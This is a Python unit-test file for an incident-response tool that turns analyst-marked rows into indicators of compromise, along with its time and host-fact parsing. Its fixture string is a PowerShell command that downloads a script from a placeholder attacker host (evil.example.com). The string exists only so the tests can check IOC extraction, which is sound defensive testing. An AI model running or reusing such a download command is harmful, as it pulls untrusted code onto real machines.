"""Marked rows and the IOCs in them. python -m unittest tests.test_marked"""
import unittest

from .base import Base

from app import hxstore, ioc, marked, store


class Marks(Base):
    EVIL = "powershell iwr http://evil.example.com:8080/a.ps1 -o x; ping 8.8.4.4; ping 10.1.2.3; SHA256=" + "C" * 64 + ",IMPHASH=" + "d" * 32

    def rows(self, *cids):
        cases = {c["id"]: c for c in next(i for i in store.list_investigations() if i["id"] == self.iid)["cases"]}
        return marked.once([m for cid in cids for m in marked.marks(store.case_db(cid), cases[cid])])

    def iocs(self): return {e["key"]: e for e in marked.investigation(self.iid)["iocs"]}

    def test_only_suspicious_and_confirmed(self):
        self.mark(self.a, ("confirmed", "Download", "T1059.001", self.EVIL), ("benign", "fine", "", "ping 9.9.9.9"), ("", "open", "", "ping 1.1.1.1"))
        m, = self.rows(self.a)
        self.assertEqual((m["title"], m["verdict"], m["mitre"], m["row"], m["files"]), ("Download", "confirmed", "T1059.001", {"cmd": self.EVIL}, ["a.zip"]))
        self.assertEqual(set(self.iocs()), {"8.8.4.4", "c" * 64, "evil.example.com"})

    def test_same_row_in_two_collections_is_one(self):
        b = self.case("PC-1", "b" * 64, "pc-1", "b.zip")
        self.mark(self.a, ("suspicious", "Download", "", self.EVIL))
        self.mark(b, ("confirmed", "Download", "", self.EVIL))
        m, = self.rows(self.a, b)
        self.assertEqual((m["verdict"], m["tags"], m["files"]), ("confirmed", ["c2"], ["a.zip", "b.zip"]))
        self.assertEqual(self.iocs()["8.8.4.4"]["hosts"], ["PC-1"])

    def test_two_computers_with_one_name(self):
        self.mark(self.a, ("confirmed", "x", "", self.EVIL))
        self.mark(self.case("pc-1", "b" * 64, "other", "b.zip"), ("confirmed", "x", "", self.EVIL))
        self.assertEqual(self.iocs()["8.8.4.4"]["hosts"][:2], ["PC-1", "pc-1 (2)"])

    def test_unfinished_collections_wait(self):
        b = self.case("PC-9", "c" * 64, None, "c.zip")
        self.mark(b, ("confirmed", "x", "", self.EVIL))
        store.update_case(b, status="running")
        self.assertEqual(self.iocs(), {})

    def test_unknown_case(self):
        with self.assertRaises(KeyError):
            marked.investigation("nope")

    def test_time_from_the_row(self):
        t = "2026-12-10 10:00:00"
        self.assertEqual(marked.own_time("conn_events", {"Event Time": t}), t)
        self.assertEqual(marked.own_time("evtx_security", {"Creation Time": t}), t)
        self.assertIsNone(marked.own_time("files", {"Creation Time": t, "Mtime": t, "created": t}))

    def test_times(self):
        self.assertEqual(marked.utc("2026-12-11T15:54:16.802Z"), "2026-12-11T15:54:16")
        self.assertEqual(marked.utc("2026-12-11T15:54:16+03:00"), "2026-12-11T12:54:16")
        self.assertIsNone(marked.utc("soon"))
        self.assertIsNone(marked.utc(None))

    def test_indicators(self):
        get = ioc.indicators
        self.assertEqual(get({"a": '["x", {"b": "\\n8.8.4.4:443"}]'}), {"8.8.4.4": "ip"})  # inside stored JSON
        self.assertEqual(get({"QueryName": "evil.example.com."}), {"evil.example.com": "domain"})
        self.assertEqual(get({"hostname": "evil.example.com"}, "hx_dnslookup"), {"evil.example.com": "domain"})
        self.assertEqual(get({"imphash": "a" * 32, "md5": "B" * 32, "sha1": "da39a3ee5e6b4b0d3255bfef95601890afd80709"}), {"b" * 32: "hash"})
        for row in ({"hostname": "pc-1.example.com"}, {"url": "http://srv.corp.example/x"}, {"url": "http://printer.local/"}, {"url": "http://intranet/"},
                    {"ip": "10.1.2.3"}, {"ip": "fe80::1"}, {"file_version": "26.3.0.1"}, {"t": "Version=26.3.0.1"}, {"t": "1.2.3.4.5"}, {"t": "a.exe"}):
            self.assertEqual(get(row, "n", "corp.example"), {}, row)

    def test_host_facts(self):
        self.assertEqual(marked.host_facts([{"release": "Windows\n11 <b>", "ip_address": "192.0.2.7:49698", "fqdn": "pc-1.corp.example"}, {"domain": "old.example"}]),
                         {"os": "Windows 11 < b>", "ip": "192.0.2.7", "domain": "old.example"})
        self.assertEqual(marked.host_facts([{"fqdn": "pc-1.corp.example", "domain": "WORKGROUP", "ip_address": "[2001:db8::1]:443"}]),
                         {"os": "", "ip": "2001:db8::1", "domain": "corp.example"})
        self.assertEqual(marked.flat("a\u202eb\x00"), "a\\x202eb\\x00")


class Upgrade(unittest.TestCase):
    def test_what_the_iris_connector_kept_is_removed(self):
        store.init()
        with store.db() as c:
            for t in ("settings", "links", "items", "declined", "jobs"):
                c.execute(f"CREATE TABLE iris_{t}(key TEXT, value TEXT)")
            c.execute("INSERT INTO iris_settings VALUES('key', 'encrypted')")
        hxstore.init(), hxstore.init()
        with store.db() as c:
            self.assertEqual(c.execute("SELECT name FROM sqlite_master WHERE name LIKE 'iris%'").fetchall(), [])


if __name__ == "__main__":
    unittest.main()
